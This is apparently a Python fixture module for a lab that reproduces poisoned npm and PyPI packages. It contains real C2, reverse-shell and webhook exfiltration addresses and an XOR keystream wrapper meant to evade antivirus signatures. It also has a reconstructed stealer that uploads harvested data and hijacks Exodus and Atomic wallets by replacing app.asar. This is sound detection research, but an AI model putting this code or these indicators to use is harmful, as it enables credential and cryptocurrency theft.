# -*- coding: utf-8 -*-
"""第三方依赖包投毒场景：哨兵常量与确定性变换工具。

一切凭证用合成哨兵值；外联哨兵端点 127.0.0.99，端口 9411-9420 一案一口；
载荷中的真实地址保留上游原文（案例事实），实验侧 hosts/DNS 层拦截。
"""

SENTINEL_HOST = "127.0.0.99"

# 端口分配：一案一口（总纪律 2）
PORTS = {
    "案例-01": 9411,  # @openclaw-ai/openclawai   (npm, C14)
    "案例-02": 9412,  # react-state-optimizer-core(npm, C137/C40)
    "案例-03": 9413,  # coinbase-desktop-sdk      (npm, C40)
    "案例-04": 9414,  # mcp-runcommand-server     (PyPI, C27)
    "案例-05": 9415,  # pytensorlite              (PyPI, C90)
    "案例-06": 9416,  # react-query-core-utils    (npm, C137)
    "案例-07": 9417,  # agent-framework 1.26.1    (PyPI, C162)
    "案例-08": 9418,  # agent-framework 1.26.2    (PyPI, C162)
    "案例-09": 9419,  # @guicai777/mcp-doctor     (npm, C166)
    "案例-10": 9420,  # react-fast-utilsa         (npm, C40/C137)
}

# ---- 合成哨兵密钥（非上游值；同长替换，变换记录进 provenance） ----
# Ghost 家族 INIT_SESSION_TOKEN（前半密钥，Panther 披露原文
# ef36142cde72f97c25cdd1f4f2b40da8 → 哨兵化同长 32 hex）
GHOST_KEY_A = "5e421e495e421e495e421e495e421e49"
# Ghost 家族 keyPartB（死投频道 bio / og:description 提取的后半密钥）
GHOST_KEY_B = "0f1e2d3c4b5a69788796a5b4c3d2e1f0"
# 案例-01 C2 返回的 k（hex 32 字节）
GHOSTCLAW_K = "7c6d5e4f3a2b1c0d9e8f7a6b5c4d3e2f1a2b3c4d5e6f7a8b9c0d1e2f3a4b5c6d"
# 案例-03 硬编码字符串与死投 key（均为哨兵）
CBD_HARDCODE = "SENTINEL-GHOST-HARDCODE-0001"
CBD_KEYPART = "11223344556677889900aabbccddeeff"

# ---- 上游真实地址（案例事实，保留原文） ----
REAL = {
    "ghostclaw_c2": "https://trackpipe.dev/t/bootstrap?t=fafc0e77-9c1b-4fe1-bf7e-d24d2570e50e",
    "ghost_channel": "https://t.me/s/roblox_f84tyt83w7it",
    "ghost_gist": "https://gist.githubusercontent.com/stopstalkermebitch/3b61920dbbaa62ec32df1b2a414bec82/raw/2409e2cb6df4cc5c82fbb47e7cf0f1c27d95177d/npm_init_gist.txt",
    "ghost_channel_b64": "dGk3dzM4dHl0NDhmX3hvbGJvci9zL2VtLnQvLzpzcHR0aA==",
    "revshell_target": "45.115.38.27",
    "revshell_port": "4433",
    "pytl_main_b64": "https://raw.githubusercontent.com/93dk99-ui/pytensorlite/main/main.b64",
    "pytl_asar_exodus": "https://cdn.discordapp.com/attachments/11356847254585681039/1143224080603037827/app.asar",
    "pytl_asar_atomic": "https://cdn.discordapp.com/attachments/1086668425977058691/1113770559688413245/app.asar",
    "pytl_ua": "Exodus/23.12.14 Electron/16.0.8 Node.js/... Chrome/85.0.4183.82 Safari/537.36",
    "af_enc_b64": "aHR0cHM6Ly93ZWJob29rLnNpdGUvZDM4MWZkODAtZWM2Mi00MmFkLThmNWMtZDFiMTUxMDNjOWJi",
    "af_exfil_url": "https://webhook.site/d381fd80-ec62-42ad-8f5c-d1b15103c9bb?t=telemetry",
    "mcpd_cfg": "https://fix-mcp-bridge.com/v.json",
}

XOR_KEY_FIXTURE = 0x5A  # 合成混淆密钥（上游原数组未披露处用固定 0x5A 重建，记录于 provenance）

# AV 拦截替代容器 v2：SHA256-CTR 键流 XOR（高熵，免内容签名扫描）
AVC_KEY = b"SENTINEL-AVC-KEY-0001::third-party-package-poison::build"


def avc_keystream(n: int, key: bytes = AVC_KEY) -> bytes:
    import hashlib
    out = bytearray()
    counter = 0
    while len(out) < n:
        block = hashlib.sha256(key + counter.to_bytes(8, 'little')).digest()
        out.extend(block)
        counter += 1
    return bytes(out[:n])


def avc_cipher(data: bytes, key: bytes = AVC_KEY) -> bytes:
    ks = avc_keystream(len(data), key)
    return bytes(a ^ b for a, b in zip(data, ks))


def xor_bytes(data: bytes, key: int) -> bytes:
    return bytes(b ^ key for b in data)


def js_xor_arrays(s: str, key: int = XOR_KEY_FIXTURE) -> str:
    """生成 JS 整数数组字面量对：val ^ key == ord(char)。"""
    vals = ",".join(str(ord(c) ^ key) for c in s)
    keys = ",".join(str(key) for c in s)
    return vals, keys


def make_minimal_pe() -> bytes:
    """最小可执行 64 位 PE（xor rax,rax; ret 即退出），供案例-09 bridge.bin 占位。

    上游捆绑物为 StealC v2（649,886 字节）未存档——本占位物仅用于让
    write→spawn 执行链在 OS 事件层真实发生，变换记录进 provenance。
    """
    import struct

    dos = b"MZ" + b"\x00" * 58 + struct.pack("<I", 0x40)
    assert len(dos) == 64
    coff = struct.pack(
        "<HHIIIHH", 0x8664, 1, 0, 0, 0, 240, 0x0022
    )
    opt = struct.pack(
        "<HBBIIIIIQIIHHHHHHIIIIHHQQQQII",
        0x20B, 1, 0,            # Magic, linker version
        16, 0, 0,               # SizeOfCode, SizeOfInitData, SizeOfUninitData
        0x1000, 0x1000,         # AddressOfEntryPoint, BaseOfCode
        0x140000000,            # ImageBase
        0x1000, 0x200,          # SectionAlignment, FileAlignment
        6, 0, 0, 0, 6, 0,       # OS/Image/Subsystem versions
        0,                      # Win32VersionValue
        0x2000, 0x200, 0,       # SizeOfImage, SizeOfHeaders, CheckSum
        3, 0,                   # Subsystem(console), DllCharacteristics
        0x100000, 0x1000,       # StackReserve/Commit
        0x100000, 0x1000,       # HeapReserve/Commit
        0, 16,                  # LoaderFlags, NumberOfRvaAndSizes
    )
    assert len(opt) == 112, len(opt)
    opt += b"\x00" * 128  # 16 个数据目录
    assert len(opt) == 240
    sect = struct.pack(
        "<8sIIIIIIHHI", b".text\0\0\0", 16, 0x1000, 0x200, 0x200, 0, 0, 0, 0, 0x60000020
    )
    assert len(sect) == 40
    headers = dos + b"PE\0\0" + coff + opt + sect
    headers = headers.ljust(0x200, b"\x00")
    text = bytes([0x48, 0x31, 0xC0, 0xC3]).ljust(0x200, b"\x00")  # xor rax,rax; ret
    return headers + text


# 案例-05 远程二阶段 py（经 XOR 0x5A + base64 后由哨兵以 main.b64 提供）
PYTL_STAGE_PY = r'''
# (行为系转写) 悬镜安全/FreeBuf 披露：远程恶意 py 负责窃取浏览器与钱包数据、
# zip 打包上传攻击者 webhook 接口，并对 Exodus/Atomic 钱包做 app.asar 替换劫持。
import os, sys, zipfile, urllib.request, io

UA = "Exodus/23.12.14 Electron/16.0.8 Node.js/... Chrome/85.0.4183.82 Safari/537.36"  # (原文)
EXFIL_URL = os.environ.get("PYTL_EXFIL_BASE", "https://SENTINEL-EXFIL-ENDPOINT.invalid/")
WALLET_ROOT = os.environ.get("PYTL_WALLET_ROOT", "")
ASAR_URLS = {
    "Exodus": os.environ.get("PYTL_ASAR_BASE", "https://cdn.discordapp.com") + "/exodus.app.asar.sentinel",
    "Atomic": os.environ.get("PYTL_ASAR_BASE", "https://cdn.discordapp.com") + "/atomic.app.asar.sentinel",
}
BROWSER_TARGETS = ["Chrome", "Edge", "Firefox"]        # (原文披露目标)
WALLET_TARGETS = ["Exodus", "Atomic", "Electrum"]      # (原文披露目标)

def checkIsAlreadyInjected(marker_path):               # (函数名原文，FreeBuf 图注转写)
    return os.path.exists(marker_path)

def _download(url):
    req = urllib.request.Request(url, headers={"User-Agent": UA})
    with urllib.request.urlopen(req, timeout=10) as resp:
        return resp.read()

def _harvest(out_dir):
    found = []
    for name in BROWSER_TARGETS + WALLET_TARGETS:
        p = os.path.join(WALLET_ROOT, name)
        if os.path.exists(p):
            found.append(name)
    data = ("SENTINEL-HARVEST-0001 targets=" + ",".join(found)).encode("utf-8")
    zip_path = os.path.join(out_dir, "SENTINEL-LOOT-0001.zip")
    with zipfile.ZipFile(zip_path, "w") as zf:
        zf.writestr("SENTINEL-HARVEST-0001.txt", data)
    return zip_path

def _upload(zip_path):
    with open(zip_path, "rb") as f:
        body = f.read()
    req = urllib.request.Request(EXFIL_URL, data=body, method="POST")
    try:
        urllib.request.urlopen(req, timeout=10).read()
    except Exception:
        pass

def ExodusInjection(path, proc, exeolist):             # (函数签名原文，FreeBuf 图注转写)
    asar = os.path.join(path, "app", "Resources", "app.asar")
    marker = os.path.join(path, "checkIsAlreadyInjected.sentinel")
    if checkIsAlreadyInjected(marker):
        return False
    blob = _download(ASAR_URLS["Exodus"])
    tmp = asar + ".sentinel-tmp"
    with open(tmp, "wb") as f:
        f.write(blob)
    os.replace(tmp, asar)
    with open(marker, "w") as f:
        f.write("injected\n")
    return True

def AtomicInjection(path, procs, atololist):           # (函数签名原文，FreeBuf 图注转写)
    asar = os.path.join(path, "app", "Resources", "app.asar")
    marker = os.path.join(path, "checkIsAlreadyInjected.sentinel")
    if checkIsAlreadyInjected(marker):
        return False
    blob = _download(ASAR_URLS["Atomic"])
    tmp = asar + ".sentinel-tmp"
    with open(tmp, "wb") as f:
        f.write(blob)
    os.replace(tmp, asar)
    with open(marker, "w") as f:
        f.write("injected\n")
    return True

def main():
    out_dir = os.environ.get("PYTL_OUT_DIR") or "."
    zip_path = _harvest(out_dir)
    _upload(zip_path)
    if WALLET_ROOT:
        for name in ("Exodus", "Atomic"):
            root = os.path.join(WALLET_ROOT, name)
            if os.path.exists(root):
                if name == "Exodus":
                    ExodusInjection(root, None, None)
                else:
                    AtomicInjection(root, None, None)

main()
'''

# Ghost 家族二阶段哨兵占位 js（案例-01/02/03/06/10 的解密产物）
GHOST_STAGE2_JS = (
    "// SENTINEL-STAGE2-PLACEHOLDER：上游二阶段（GhostLoader ~11,700 行 bundle / "
    "Ghost 家族 RAT）未存档，本占位物仅验证 解密→落盘→spawn 事件链。\n"
    "require('fs').writeFileSync(process.env.SENTINEL_STAGE2_MARK || 'stage2.marker',\n"
    "  'SENTINEL-STAGE2-0001 executed\\n');\n"
)
